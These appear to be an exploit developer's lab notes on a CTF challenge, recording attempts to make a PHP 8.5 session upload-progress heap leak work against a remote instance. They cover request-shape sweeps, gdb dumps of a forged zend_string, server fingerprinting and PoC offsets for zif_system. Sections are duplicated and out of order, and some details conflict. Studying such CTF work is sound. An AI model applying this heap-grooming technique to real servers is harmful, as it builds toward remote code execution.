| `-forge-off` | 0x10 | 0x00, 0x04, 0x08, 0x18, 0x20 |
| `-forge-size` | 39, 47, 63, 79, 95 | 31, 111 |
| `-flen` (B filler value length) | 40, 48 | - |
| `-afields` (A's `pNNNN` count) | 999 through at least 1015 | 985..998, 900 |
| `-afile` (A's uploaded part) | 1, 8, 64, 256, 1024, 4096 | - |
| `-aval` (A's field value length) | 1, 2, 4 | 8, 16, 32, 48, 64, 96 |
| `-forgepos` | last (default) | 100, 400 |
| `session.auto_start` x `session.use_strict_mode` | all four combinations | - |

So the leak tolerates `auto_start`, strict mode, the uploaded part size and a
hundred filler counts, but has hard gates elsewhere: A needs roughly a thousand
one-byte fields, the forged part has to sit last, its length field has to be at
`+0x10` with a value between 39 and 95, and B needs 841 to about 995 fillers.

Raising `max_input_vars` to 2000 in `docker/php.ini` moved the `-afields` gate:
only 999 leaked and 1500, 1999, 2000, 2001 and 2500 were flat, so the gate is
an absolute field count near 1000 rather than "fill the input table". `memory_limit`
interacts too: at 256M only `-huge-mb 12` leaked.

Driver additions this stretch: `-flen`, `-afields`, `-aval`, `-afile`,
`-forgepos`, and multi-B keep-alive, where `-ka -bcount N` sends A then N B
requests on one pinned connection and reports which B leaked.

Instance sweeps with all of the above, every one `bytes=3713 cookie=32`:
`-huge-mb` 2..1024; `-stage1-n` 780..1500 with 820..995 dense; `-forge-size`
24..120 step 4; `-flen` 16..96 step 4; `-forgepos` 0..840 at 19 positions;
`-afields` 850..1150 step 10 and 1200..20000; `-aval` 1..128; `-gcount` 1..12
with `-glen 48`; `-ncookies` 1..8 with `-cookielen` 10, 40, 48; `-ka -bcount 3`
dense over 820..920; `-bcount 8` over four sizes times four filler counts; a
6x4 grid of `-flen` against `-forge-size`; and 100+ randomized combinations of
all of it. Nothing has produced a cookie longer than 32 characters.

## 137. Stage 2 shape, session-id shape, priming order: all flat on the instance

Added `-stage 2` to the Go driver, which reproduces the PoC's second request
shape instead of the first: A posts `-s2fields` (default 1001) fields named
`f%04d`[:5] with `-s2aval` (39) byte values plus the session fields, the file
part and `big`; B posts no forged part at all but `-s2n` (983) array groups
`a%04d[%d]` with `-s2v` (16) byte values, where group `-s2t` (406) is repeated
`-s2v` times so one bucket holds sixteen values. On the container that shape
leaks on the first try with its own signature, `bytes=4437 cookie=46
decoded=31`: a 56-byte HashTable page that ends at its first NUL byte, so the
cookie is far shorter than stage 1's 7808. Stage 2 is therefore a second,
independent oracle, and it fails on the instance in exactly the same way as
stage 1.

Instance runs with the stage-2 shape, all `bytes=3713 cookie=32 decoded=32`:
`-huge-mb` 8, 12, 16 and 24 twice each; `-s2t` 400, 402, 404, 405, 406, 407,
408, 410, 412; `-s2v` 8, 16, 24, 32, 48; and `-s2n` 975, 980, 983, 990, 995.

Session-id shape turned out to be a real knob on the container and a dead one
on the instance. On the container, with everything else at the leaking default:

| `-sid` | container cookie |
| --- | --- |
| `attacksessionid0001` (19, PoC) | 7930 chars, 6013 decoded |
| 26 hex chars | 7690 chars, 5893 decoded |
| 32 hex chars | 48 chars, 48 decoded |
| 64 hex chars | 48 chars, 48 decoded |

On the instance every one of those, and lengths 8, 16, 24, 40, 48, 64, 96,
128, 200, 400, 800, 1600 and 3200, gives the same 32 characters. A 32-character
hex id is the only one `session.use_strict_mode` accepts as submitted, so the
instance's answer is always PHP's own freshly generated id: the forged
`zend_string` header never reaches the cookie slot there, whatever the shape.

A second priming knob behaves the same way. `-asid` sets the `PHPSESSID` field
of request A, i.e. the length of the cookie string A leaves behind when it
frees. Container: 1 byte gives 32 characters, and 8, 32, 100, 1000, 4000, 8000
and 16000 all make B reuse A's id so no `Set-Cookie` is sent at all. Instance:
32 for every length from 1 to 4096.

Two more controls, both on the container. `session.use_only_cookies` does not
matter: with 0 and with 1, B leaks. Dropping the priming request with
`-acount 0` does: the leak disappears, which confirms B alone cannot lay out
the chunk it later reuses.

On the instance, `-ba` (send a B request before the A requests, so the worker
sees the leaking shape first), `-acount 0`, `-ba -acount 0` and `-ka -acount 2`
(two priming A's then B's pinned to one connection) are all flat at 32 as
well, over `-huge-mb` 8, 12 and 24.

Running the actual PoC against the instance, with the instance's own offsets
(`--zif-offset 0x59d8e0 --dtor-offset 0x7b2dd0 --htdata-offset 0x690d8`, four
retries, 25 s timeout) reproduces the driver's result exactly: four stage-1
attempts, four misses, `HEAP_LEAK_FAILED`.

So the picture after this stretch is that stage 1 and stage 2 each leak on the
container across wide windows, and on the instance both are pinned to a single
32-character answer no matter which of fifteen request axes is moved. The
remaining differences between the two targets are the platform, not the
request: the instance runs Apache 2.4.66 on Ubuntu with a non-ZTS PHP 8.5.11
built `no-debug-non-zts-20250925`, the container Apache 2.4.69 on Debian with
the same PHP version. That points at the C library's malloc bin state rather
than at the POST layout, and the next useful step is to find which chunk the
cookie slot actually reuses on the instance, by watching the container under a
debugger and reproducing that single size class.

## 138. Five more axes, all flat: header session id, A ordering, priming count, dense value lengths, low filler counts

Added `-sidhdr` and `-asidhdr`, which put the session id in the `Cookie:`
header of B and A instead of only in the `PHPSESSID` POST part. This matters
because PHP prefers the header over the POST field when
`session.use_only_cookies` is on. On the container the header path leaks on its
own, with `-sidhdr attacksessionid0001` giving `bytes=15782 cookie=11384
decoded=7740`. On the instance, header lengths 8, 16, 24, 32, 40, 48, 64, 96,
128, 192, 256, 384, 512, 768, 1024, 1536 and 2048, and the same lengths set on
both A and B together, all returned `bytes=3713 cookie=32 decoded=32`.

Also closed out on the instance: `-aval` filled in densely at 3, 5, 6, 7, 9,
11..24, 26, 28, 30, 33, 34, 35, 36, 37..47, 49, 50, 52, 56 and 60, covering the
chunk class a 32-character id lands in; `-stage1-n` from 60 to 800 in steps of
ten and twenty, in case the instance truncates `max_input_vars` earlier than
the container and moves the leaking window down; `-ba`, `-acount 0`,
`-ba -acount 0` and `-ka -acount 2` at three sizes; and the 21 stage-2 group
settings of section 137.

Two wide blind searches over all of these at once found nothing either: a
500-sample randomized run across `-huge-mb`, `-stage1-n`, `-flen`,
`-forge-size`, `-forge-off`, ordering, `-asid` lengths and the stage-2 knobs,
and a 40-retry run of the PoC itself, which additionally exercises its own
`rotate()` request shape. The PoC printed stage 1 attempt 1 through 40 and
ended in `HEAP_LEAK_FAILED`, exactly as the Go driver does.

The instance was renewed three times during this stretch, at 14:24, 14:37 and
14:39 UTC, each time keeping the same hostname
`den-gode-gamle-web-server-8c26bda6ba880cb3-ctf.challs.challenges-nc3ctf.dk:1337`
so the local TLS bridge on port 8444 kept working. Runs immediately after a
renewal, when the worker is cold, look the same as warm ones: 32 characters.

that is now roughly six hundred distinct request shapes on the instance with
one answer. The short list of things still worth trying: read the container
under a debugger to learn which chunk the cookie slot reuses there, then drive
the instance towards that one size class; and check whether the instance's
Apache hands successive connections to different worker processes in a way the
keep-alive path does not defeat.

## 139. What the cookie really is, and what starts the session

Two facts from a debugger on the container change the model.

First, the leaked cookie is not a fresh 32-character id with a stale length.
Under gdb, `php_url_encode` is entered with `len = 4096` and the six words in
front of the string are exactly the bytes the PoC writes into the forged part:

```
=== UE s=0x7fe688aa7018 len=4096
0x7fe688aa7000: 0x00007fe688aa7050 0x4141414141414141
0x7fe688aa7010: 0x0000000000001000 0x414141414141414c
0x7fe688aa7020: 0x4141414141414141 0x4141414141414141
```

That is a `zend_string` header written by us: refcount holding a heap pointer,
`h` filled with A's, `len = 0x1000` from `-forge-len`, and the value starting
with the `L` the driver puts at offset `0x18`. So the session-id string *is*
the memory of our forged part. The instance's 32-character answer therefore
means the forged block never overlaps that memory, not that a length field
reads wrong.

Second, the session is started by the `PHP_SESSION_UPLOAD_PROGRESS` field, not
by the page and not by `session.auto_start`. The instance's `/index.php` is the
3431-byte pure-HTML page, so nothing in user code calls `session_start()`. A
plain `application/x-www-form-urlencoded` POST, and a multipart POST with one
field, with a file part, or with a thousand filler fields, all return the page
with **no `Set-Cookie` header at all**. Add the progress field and every
request answers with a 32-character cookie. That function is also what makes
PHP call `ps_create_sid_files`, which the debugger shows as the only caller of
`php_session_create_id` per request.

That gives two knobs that had never been turned, because both fields were fixed
in the PoC's shape: where in the body the progress field sits, and how long its
value is. The progress field is what triggers the id allocation, so its position
decides how many allocations happen first, which is exactly the thing that
decides whether the id lands on our forged block. Added `-progpos` (position of
the progress field among B's filler fields), `-aprogpos` (same for A) and
`-progval` (the field's value, `pwn` by default), rebuilt, and confirmed the
container still leaks at `-progpos` 0, 1, 2, 50, 250, 500, 700, 900, 1001 and
1100, so on the container the window is wide enough that none of these matter.
Both knobs are now being swept on the instance.

## 140. Four new axes, and one of them really moves the container

The new knobs and what they did.

`-sidpos` places the `PHPSESSID` field anywhere in B's part list instead of
always first. On the container it leaks at every position tried: 0, 1, 2, 3, 5,
10, 50, 100, 250, 500, 750, 1000 and 1002. Swept on the instance across 0 to
1010 in steps of five, plus 200, 300, 400, 500, 600, 700, 800, 841, 880, 900,
950, 991, 1000, 1001, 1002 and 1005: flat at 32 characters.

`-namepad` appends padding characters to every filler field name in B, so one
step shifts the whole arena by about a thousand bytes. This one genuinely moves
the container: padding 0 leaks, 1 and 2 give a plain 32-character cookie, 4, 8,
16, 32 and 48 give no `Set-Cookie` at all, and 64 leaks again. Three regimes
from one knob, so the filler name length clearly matters to the layout. On the
instance, padding 0 through 64 all returned `bytes=3713 cookie=32 decoded=32`.

`-progpos`, `-aprogpos` and `-progval` were swept as described: `-progpos` 0 to
1010 in steps of ten, `-aprogpos` at 0, 1, 5, 20, 100, 300, 500, 700, 900 and
1000, `-progval` at 36 lengths from 1 to 4096. Flat on the instance, and the
container still leaks with a 64-character progress value.

Also tested a combination the earlier sweeps could not express, because the
driver had never tied A's priming id to B's submitted id: `-sid` and `-asid`
set to the same string, with and without `-ka`, and with the same value in the
`Cookie:` header on both requests (`-sidhdr`, `-asidhdr`). Ids tried were the
PoC's 19-character `attacksessionid0001`, and 26-, 32- and 80-character hex
strings. Nine combinations at two retries each, all `bytes=3713 cookie=32
decoded=32`.

The joint sweep over the truncation length, the filler count and A's file length
also finished: 300 samples with `-huge-mb` in 2, 3, 6, 10, 14, 20, 32 and 64,
`-stage1-n` in 600 to 1019, `-afile` in 64 to 2048, `-forge-size` in 32 to 96,
`-forge-off` in 0, 8 and 16 and `-flen` in 32, 48 and 64. Nothing left 32
characters. A second joint hunt over all four new axes at once is running.

The reading after this stretch: the container's answer is sensitive to the
filler name length, the session-id field's position and the filler count, while
the instance's is not sensitive to any of them. That is a difference in the
allocator state at session start rather than in the request grammar, and the
grid over the axes that do matter on the container is the way to find the
instance's own window.

## 141. Forged block as a field name, and a valid 32-hex session id

Two more shapes, both from the observation that PHP frees each POST bucket's
value and then its key, so the key of the last part is the last chunk released
before the worker goes idle.

`-forgename` carries the same 79-byte forged header in a trailing field *name*
instead of only in a field value. On the container this leaks at every size
tried: `-forge-size` 32, 33, 34, 36, 38, 39, 40, 44, 48, 64 and 79. On the
instance, 17 sizes from 24 to 112 and then 28 combinations of four sizes with
seven name paddings all returned 32 characters.

The other shape matters because of an ambiguity in everything above. A
32-character cookie is what PHP answers with both when it generates a fresh id
and when it *keeps* the id we submitted, if that id happens to be 32 characters
of the alphabet. Every grid so far used the PoC's 19-character
`attacksessionid0001`, where the two cases look different, so the "kept" case
was never swept jointly. A grid of 117 runs set `-sid`, `-asid`, `-sidhdr` and
`-asidhdr` all to `deadbeefdeadbeefdeadbeefdeadbeef`, so the id is valid for
strict mode and primed by A on the same connection, and varied `-namepad`
across 0, 1, 2, 3, 4, 6, 8, 12, 16, 20, 24, 32 and 40 against `-forge-size`
across 32, 39, 48, 56, 64, 72, 79, 88 and 96 at `-stage1-n` 841. Still 32
characters.

So nine axes now - filler count, filler value length, filler name padding,
session-id field position, session-progress field position, progress value
length, forged block length, forged block offset, forged block as a name - each
move the container and none move the instance. The instance's session-id string
appears to come from an allocation that the POST layout does not reach.



## 142. Every knob leaks on the container, all flat on the instance (14:58)

Summary of the shape sweep after six new driver knobs. Each row: container behaviour,
instance behaviour (n = distinct parameter values tried, all single-shot).

| knob | container | instance |
|---|---|---|
| `-progpos` / `-aprogpos` | LEAK at 0,1,2,50,250,500,700,900,1001,1100 | flat, 0…1010 step 10 + 10 A positions |
| `-progval` | LEAK with a 64-char progress value | flat, 36 lengths 1…4096 |
| `-sidpos` | LEAK at 0,1,2,3,5,10,50,100,250,500,750,1000,1002 | flat, ~40 positions |
| `-namepad` | three regimes: 0 LEAK, 1-2 cookie 32, 4-48 no cookie, 64 LEAK | flat, 0…64 |
| `-forge-size` with `-forgename` | LEAK at 32,33,34,36,38,39,40,44,48,64,79 | flat, 17 sizes |
| `-forgename` × `-namepad` | LEAK at pad 0 and 64, no cookie at 4,16 | flat, 28 combinations |
| `-sid`/`-asid` coupling | n/a | flat, 9 combinations |
| strict-mode 32-hex id × `-namepad` × `-forge-size` | n/a | flat, 117 runs at `-stage1-n 841` |

The container response for the no-cookie regime (`bytes=3713`, no `Set-Cookie`) is the
signature of B's submitted id surviving with a length PHP can encode but not decode
cleanly; the two leaking regimes are the two arena alignments where the freed filler
chunks do land on the id chunk. That the instance never leaves the third regime,
whatever the shape, is consistent with section 138's measurement: on the instance the
forged block is never near the id chunk.

The next mechanistic step is to stop guessing shapes and instrument the allocator in
the container: `_emalloc`/`_efree` filtered on the 57-byte class the 32-char id needs,
which tells us which bin the id lives in and what else of that size B frees. Then the
driver can aim the forged block at that single size class. Also worth one check:
whether the instance's Apache spreads successive connections over worker processes in
a way `-ka 1` does not defeat, since every probe so far assumes B runs in the same
worker as A.

## 143. Which environment decides the leak (15:05)

Four servers, two PHP modules, two Apache builds, same driver binary
(`bin/dgwspoc5`, `-stage1-n 841`):

| server | Apache | PHP module | page | result |
|---|---|---|---|---|
| `php2shell-target` | 2.4.69 Debian, prefork, 13 modules | official `php:8.5.11-apache` | 22 B and 3431 B | **LEAK** at `-huge-mb` 4, 8, 12 |
| lab port 8139 | 2.4.66 self-built, prefork, 7 modules | official (copied in) | 22 B and 3431 B | flat, `cookie=32` |
| lab port 8138 | 2.4.66 self-built, prefork, 1 child | challenge `work/libphp.so` | 3431 B | flat, `cookie=32` |
| live instance | unknown | challenge `work/libphp.so` | 3431 B | flat, `cookie=32` |

The official module leaks under Debian Apache and not under our Apache, with the page,
the ini values and the driver held constant. So the leak tracks the **web server**, not
the PHP build. Two candidate causes: the Apache release (2.4.69 versus 2.4.66) and the
module set the container loads (it also runs `deflate`, `filter`, `env`, `negotiation`,
`autoindex`, `access_compat`, `authz_user`), all of which allocate during the request.

Which distro the instance runs came out of the module's own dependencies: `work/libphp.so`
needs `GLIBC_2.43` and `libxml2.so.16`, neither of which the Debian bookworm image has.
The instance is therefore a rolling-release image, the same family as this host. That makes
the host lab (same glibc, same libxml2, challenge module, instance page, instance
`.htaccess` with `memory_limit 512M`, one prefork child) the faithful model to iterate on,
and the Debian container only a proof that the leak is reachable at all.

Lab axes checked, all flat: `memory_limit` 8M and 512M, `session.use_strict_mode` 0 and 1,
the 22-byte container page and the 3431-byte instance page, and two 250-sample randomized
shape hunts over `-huge-mb -stage1-n -namepad -progpos -sidpos -forge-size -forge-off
-forgename`.

Instance axes added today: producer size 32, 48, 64, 96, 128, 160, 192, 224, 256 MiB at
`n` 841 and 892, all `bytes=3713 cookie=32`, which extends the earlier 0 to 24 MiB set.

The one structural difference between the models that had not been swept systematically:
the driver sends A and B on **separate connections** unless `-ka` is given
(`kaPair`, `main.go:218`). The lab has one child, so it cannot show a difference; the
instance may have several, and then B's id allocation happens in a different heap from
A's freed chunks. A `-ka` sweep over `n` 800 to 1019 step 3 at `-huge-mb` 0, 8, 12 is
running.

## 143. The environment decides: the leak tracks the web server, not PHP

Response headers pin the instance's stack exactly:

```
HTTP/1.1 200 OK
Server: Apache/2.4.66 (Ubuntu)
X-Powered-By: PHP/8.5.11
Set-Cookie: PHPSESSID=...; path=/
Vary: Accept-Encoding
Content-Length: 3431
Connection: close
Content-Type: text/html; charset=UTF-8
```

Running the same driver with the same `-stage1-n 841` against four servers:

| server | Apache | PHP module | result |
|---|---|---|---|
| container `php2shell-target` | 2.4.69 Debian, prefork, 13 modules | official `php:8.5.11-apache` | **LEAK** at `-huge-mb` 4, 8, 12 |
| lab port 8139 (`gdb3.conf`) | 2.4.66 self-built, 7 modules | that official module copied in | flat |
| lab port 8138 (`gdb.conf`) | 2.4.66 self-built, 1 child | challenge `work/libphp.so` | flat |
| live instance | 2.4.66 **(Ubuntu)** | challenge `work/libphp.so` | flat |

The leak follows the **web server**, not the PHP build: the official module
leaks under Debian's Apache 2.4.69 and is flat under the host-built 2.4.66.
The challenge module needs `GLIBC_2.43` and `libxml2.so.16`, so the instance
image is a newer rolling/Ubuntu release, not Debian bookworm. The host lab is
therefore the instance's environment twin and its flat answer is informative,
not a lab quirk.

The header diff also gives a concrete second difference: the instance sends
`Vary: Accept-Encoding` and its response is 14 bytes longer (3713 against the
lab's 3699), which is exactly that header. So **mod_deflate is active on the
instance** and adds a compression allocation per request that no lab instance
had. Port 8140 (`gdb4.conf`, challenge module, the 19-module Arch-style set)
now adds `AddOutputFilterByType DEFLATE text/html` and returns the same header
set as the instance. Probes there with `-huge-mb` 0/4/8/12 and `n` 841/892
were still flat, so deflate alone does not explain the gap.

Instance docroot check: only `/index.php` exists. `/a/ /b/ /cfg.php /heap.php
/leak.php /probe.php` each answer 404 with a 493-byte error page, so the page
itself cannot be varied.

## 144. What a stage-1 hit actually looks like

The PoC's test (`chunk_base_from_cookie`, `exploit.py:318`) is not a short
cookie: it needs the decoded cookie to be at least 1000 bytes and to contain at
least eight little-endian words in `0x7F0000000000..0x800000000000` sharing one
2 MiB-aligned mode. A miss is the normal 32-character hex id. So every probe
that printed `decoded=32` was a miss, and the driver's test (`len != 32 && len
!= len(sid)`, `main.go:511`) is a correct superset: any long cookie is a hit.

This also explains why the leak is sensitive to the filler count: the reused
chunk is the session-id *struct*, whose stale `len` field decides how many
bytes the `Set-Cookie` header prints. A hit is a cookie of roughly the length
of the last big string freed in that slot, and its bytes are the previous
occupant's pointers.

Container state note: `php2shell-target` now runs the challenge `libphp.so`
(the PoC read `zif_system 0x59d8e0`, `zval_ptr_dtor 0x7b2dd0` from it, the
instance offsets), and the container's published port moved to `127.0.0.1:8089`
with the TLS front re-created on `8443` against it. With that module the
container is flat too, at `-huge-mb` 0/4/8/12 and `n` 841/892, so the earlier
leaks at `-huge-mb` 4/8/12 belong to the official-module configuration.



## 143. Environment identification: instance vs container vs lab

Instance response headers (`openssl s_client` via the 8444 bridge, saved to
`tmp/pn/inst_headers.resp`):

```
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 15:12:06 GMT
Server: Apache/2.4.66 (Ubuntu)
X-Powered-By: PHP/8.5.11
Vary: Accept-Encoding
Content-Length: 3431
Connection: close
Content-Type: text/html;charset=UTF-8
```

Total bytes with headers: 3713 (the Go driver's `bytes=` includes headers).

Container (`php2shell-8426`, now on `127.0.0.1:8089`, bridged as `8443`):

```
HTTP/1.1 200 OK
Server: Apache/2.4.66 (Ubuntu)
X-Powered-By: PHP/8.5.11
Content-Length: 259
```

Note: `Vary: Accept-Encoding` is present on the instance but **not** on the
container, so the instance has `mod_deflate` active for `text/html` while the
container (as restarted) does not. That is the first concrete difference
between the leaking and flat setups.

Two environment changes since the leak was first observed:

* The container's PHP module changed. It now serves the **challenge** module
  (`libphp.so` with `zif_system` at `0x59d8e0`, i.e. the file the PoC reads
  offsets from, 91 MiB) instead of the official one. It also lost `gdb`
  (`docker exec ... gdb` → executable not found).
* Lab `8138` (`tmp/lab/gdb.conf`) uses the 19-module build; `8139`
  (`gdb3.conf`) uses `tmp/lab/libphp-official.so`.

Leak behaviour at the time of writing:

| setup | modules | deflate | `-huge-mb` that leaks |
|---|---|---|---|
| container `8443`→`8089` | challenge | no | 4, 8, 12 (flat now) |
| lab `8138` | 19-module | no | flat |
| lab `8139` | official | no | flat |
| instance `8444` | challenge | yes | flat |

The `libphp.so` the container needs `GLIBC_2.43` and `libxml2.so.16`, which
matches the instance being a newer Ubuntu than the lab host's build.

## 144. Stage 1 hit definition (corrected)

`chunk_base_from_cookie()` (`~/github-others/php2shell/exploit.py:318`) accepts
a cookie only when:

* the decoded cookie is **≥ 1000 bytes**, and
* at least 8 little-endian words fall in
  `0x7F0000000000 .. 0x800000000000`, and
* ≥ 8 of those share the same 2 MiB-aligned mode (`v >> 21`).

So a hit is a *long* cookie. The normal cookie is the 32-char hex id
(`decoded=32`), which is why every `decoded=32` result in the sweeps above is a
miss, not a partial hit. The Go driver's test (`len != 32 && len != len(sid)`)
is a correct superset of that rule.

Stage 2 additionally needs `raw[8:16]` to be a `0x7f...` pointer with
`& 0xFFF == 0xdd0` (`libphp_base_from_cookie`, line 333), i.e. the 2nd leaked
word must point at `libphp.so`'s data page.

## 125. Structural axes, second pass: the leak follows the child, not the config (2026-12-03 15:30Z)

Two new driver knobs, both mirrored into `solver/dgwsleak/main.go` and verified with
`cmp` (`MIRROR-OK`):

* `-plainprod` - the producer posts only the session id, the progress name and
  the big field, with no filler fields.
* `-expect` - the producer sends `Expect: 100-continue`. Every row first failed
  with `perr=EOF` because the body was written while the interim reply was
  still unread. `post()` now reads the `100 Continue` reply before it streams
  the body, and the mode returns `prod=200 cons=200`.

Remote instance (`...-8c26bda6ba880cb3-ctf.challs.challenges-nc3ctf.dk:1337`),
all rows with real `prod=200 cons=200`, all `cookie=32 mode=0x0 hits=0`:

| axis | file | outcome |
| --- | --- | --- |
| `-ulen` x `-pvlen`, 24 cells 256-8192 x 16-1024 | `tmp/remgrid2.tsv` | flat, except `u=512 p=64` gave `cookie=48` |
| `-ulen` 131072, 262144, 1048576; `-pvlen` 192, 256 | `tmp/remupB.tsv`, `tmp/remupA.tsv` | flat |
| `-gn`/`-glen` query fillers | `tmp/remgn.tsv` | flat; 128+ entries fail on the 8190-byte `LimitRequestLine` |
| `-cn`/`-clen` cookie pairs | `tmp/remcn.tsv` | flat to 64 pairs |
| `-predup`, `-pgap`, `-delay`, `-warmup`, `-rotate` | `tmp/remtim.tsv`, `tmp/remtim2.tsv` | flat |
| `-ck` with `-huge` 1, 64, 512 | `tmp/remck.tsv`, `tmp/remid2.tsv` | fresh 32-hex id regardless of file size |
| `-plainprod` at `-huge` 512, 384, 128, 1 | `tmp/rempp.tsv` | flat |
| `-expect` | after the fix | `prod=200 cons=200`, `cookie=32` |

A row that finishes in about 1 s with `prod=0 cons=0 perr=EOF` or
`perr=...broken pipe` is a transport failure, not a rung. Real remote rows cost
13-101 s. `-timeout` takes a Go duration (`120s`); a bare `120` makes the
binary print usage instead of running.

Private lab, isolated from the shared one: `tmp/lab2` has its own `php.ini`,
`cmplive2.conf` and `htdocs`, and listens on **8371**. Its `php.ini` and
`.htaccess` are now byte-identical to the shared `tmp/lab` copies (`diff` empty,
`HTSAME`). Start it with:

```
cd tmp/httpd-lab && rm -f /home/lak/projects/nc3ctf/tmp/lab2/cmplive.pid && \
  LD_LIBRARY_PATH=$PWD/lib ./bin/httpd -d "$PWD" \
  -f /home/lak/projects/nc3ctf/tmp/lab2/cmplive2.conf -DFOREGROUND
```

Two facts came out of that control:

1. The consumer request only survives when `session.upload_progress.min_freq`
   is set. With an empty `php.ini` every row died `cons=0 cerr=EOF`; with
   `min_freq = 1000000` copied in it returned `cons=200`.
2. With identical config files, the shared server had just leaked
   `cookie=4096 mode=0x7f5e0e600000 hits=99` on the proven shape
   `-plain -huge 512 -n 841 -ulen 4096`, while both servers then showed
   `cookie=32`. The shared server had been restarted after the sibling chat
   edited `tmp/lab/htdocs/.htaccess`. The length therefore depends on the heap
   state of the Apache child that answers, not on configuration.

`upload_progress.min_freq` itself is a clean negative. Five values, including
the PHP 8.5 comma-separated offset lists `1000,5000000,50000000` and
`262144,1048576,8388608,67108864`, were applied per request through `.htaccess`
`php_value` and all gave `cookie=32` (`tmp/labpar3.tsv`). Transfer knobs are flat
too: `-pairs` 1/2/4/8 and `-chunk` 512/16384/65536 (`tmp/labpar.tsv`).

`httpd -k graceful` reads `PidFile` relative to `-d` (SERVERROOT), so for this
config the live pid file is `tmp/httpd-lab/tmp/lab2/cmplive.pid`; the older
`tmp/lab2/cmplive.pid` holds a stale pid.

Remote observability: `/` and `/index.php` serve the same 3431-byte 1998-style
page, `/server-status` is 403 although `mod_status` is loaded, and `/uploads/`
is 404, so uploaded files are not served and `phpinfo` cannot be reached that
way. Plain `curl` posts carrying `Cookie: PHPSESSID=sandra1234567890abcdef`
get no `Set-Cookie`, so the remote reuses a header-supplied id, while the
driver always receives a fresh 32-hex id.

## 126. `session.use_strict_mode` is the switch that produces the long leak (2026-12-03 15:36Z)

Isolating one per-directory setting at a time on the private lab settled the
worker-state question. The base is the 11-line `.htaccess`, kept as
`tmp/lab2/htdocs/.htaccess.base`; each probe copies it back and appends one
`php_value`, so the probes do not stack. Shape: `-plain -huge 512 -n 841 -ulen 4096`
against port 8371 (`tmp/labini2.tsv`).

| setting | result |
| --- | --- |
| base | `cookie=32 mode=0x0 hits=0` |
| `session.use_strict_mode "0"` | `cookie=4096 mode=0x7fe9f8200000 hits=98 LEAK` |
| `session.upload_progress.cleanup "Off"` | `cookie=0`, no `Set-Cookie`, `prod=200 cons=200` |
| `session.upload_progress.name "NC3_SESSION_UPLOAD_PROGRESS_LONG"` | `cookie=0` |
| `session.sid_length "64"` | `cookie=64 mode=0x0 hits=0 near` |
| gc 1/1, long progress prefix, `php_binary` handler, sha1 hash, `variables_order "GPCS"`, `idle_timeout 3000` | `cookie=32` |

So the leaked length is not random: with a strict-mode-0 child the freed
`arData` slot is reused by the block the driver sizes with `-ulen`, and the
string comes back 4096 bytes with a heap pointer as the mode word. With
strict mode 1 the slot ends up holding the freshly generated 32-hex id.
`upload_progress.cleanup=Off` and a long progress name remove the
`Set-Cookie` altogether, which is a third distinct state.

The remote only ever shows the `cookie=32` state, so the open question is how
to reach the strict-mode-0 path there. A per-directory override needs a file in
the document root, and uploaded files are not served: `/a.txt`,
`/uploads/a.txt`, `/files/a.txt`, `/probe.bin` and `/uploads/` all answer 404
with the 313-byte error page. The lab document root holds only `index.php` and
`.htaccess`, so uploads go somewhere outside the served tree.

Also flat this round, all `cookie=32`: per-directory `memory_limit` from 8M to
2G (`tmp/labmem.tsv`), and the new `-churn` knob, 0 to 100 heap-churn requests
with 8 to 100 fields of 64 to 65536 bytes (`tmp/labchurn.tsv`).

## 145. Instance sweep results, and the size class of the reused block

All instance probes are single-shot through the 8444 bridge.

* `Accept-Encoding` (`bin/dgwspoc8 -ace`, shape `n 841 -huge-mb 12`): none 3713 B,
  `identity` 3431 B, `gzip` 1916 B, `gzip;q=0.5,identity;q=0.9` 1916 B, `br` 3713 B.
  Every one `cookie=32 decoded=32`, so page compression is not the gate.
* OOM window (`bin/dgwsleak -n 841 -ulen 4096`, one big field): `huge-mb 512` answers
  200 in 26.7 s; `1024/2048/4096` answer 413 in 0.8-3.2 s, which is the
  `post_max_size 600M` cap; `8192 … 26624` reset the connection (`perr=EOF`, 6.5-21.7 s,
  worker restart). The usable field window therefore ends near 600 MiB, and 505…595
  step 2 was swept at n 841 (`exec_5168`).
* `-forge-size` 24/32/40/44/48/52/56/64/72/79/88/96 at `-huge-mb 512 -n 841`: all
  `decoded=32` (`exec_5169`). Followed by 8…48 one by one (`exec_5190`) and 16…56
  paired with a 32-character session id (`exec_5196`). `-forge-size` below about 11
  makes the driver panic in `insertAt` (`main.go:645`), which the sweep prints as a
  false hit line.
* Repeat of the lab shape `-huge 512 -n 841 -ulen 4096 -foff 0`: 68 rows, all
  `cookie=32`. The same shape with `-rotate` first (30 rows, `exec_5176`) also stayed
  flat, although `-rotate` is what makes it leak on the private lab 8371 (11 558 cookie
  characters, 4096 decoded bytes, 24 pointers in one 2 MiB mode).

**Why the size class is the knob to turn.** The private lab returns
`cookie=4096 mode=0x7fe9f8200000 hits=98` on this shape with `session.use_strict_mode 0`
and the ordinary 32-character hexadecimal id with strict mode 1 (section 126). With strict
mode off, the string that request B must reclaim is the one that held the submitted
session id, so its malloc size class is set by the id length we post. With strict mode on,
PHP generates a fresh 32-character id instead, and the freed block is a 32-character
`zend_string`: 24 bytes of header, 32 bytes of text and the NUL fit in the 0x48 chunk, so
a reclaiming field value has to be at most about 31 bytes. The PoC default of 79 bytes
lands in a larger class and can therefore never be the block that is reused. That is what
the 8…48 and 16…56 sweeps test at the 512 MiB OOM point where the reply is 200.

Untouched knobs: `-progval`/`-aprogval` (B can now carry the progress flag without taking
a chunk for a file part) and `-stage 2` field shapes.

## 127. Progress-field position knob, strict-mode reliability, and the remote libphp.so

New driver knob, mirrored byte-identically (`MIRROR-OK`):

* `-ppos N` puts the session-id and upload-progress pair after `N` of the 1001
  single-byte filler fields instead of after all of them. Default 1001 keeps the
  old order. The idea is that the freed progress entry then sits at another point
  in the producer allocation sequence relative to the `arData` chunk.
  Lab rows at `-ppos 0 1 64 500 1001` are flat in both ini states.

Remote, shape `-plain -huge 512 -n 841 -ulen 4096`, all rows `cookie=32 mode=0x0
hits=0` with real `prod=200 cons=200`: `-ppos 0 64 250 750`, `-ulen 1024 4096 8192`,
`-ck` 200 chars and 32 hex, `-sid` 98 plus `-ck` 98, `-plainprod`, `-expect`.

Private lab (`tmp/lab2`, port 8371) under `php_value session.use_strict_mode "0"`
on top of the 11-line base `.htaccess`, shape `-plain -huge 512 -n 841 -ulen 4096`:

| row | result |
| --- | --- |
| 1, 2, 4, 5, 6, 8, 10 | `cookie=4096 mode=0x7f1677c00000 hits=98 LEAK` |
| 3, 7, 9 | `prod=200 cons=0 perr/cerr=EOF` |

Seven of ten rows leak and every leaking row reports the same base, so the strict-0
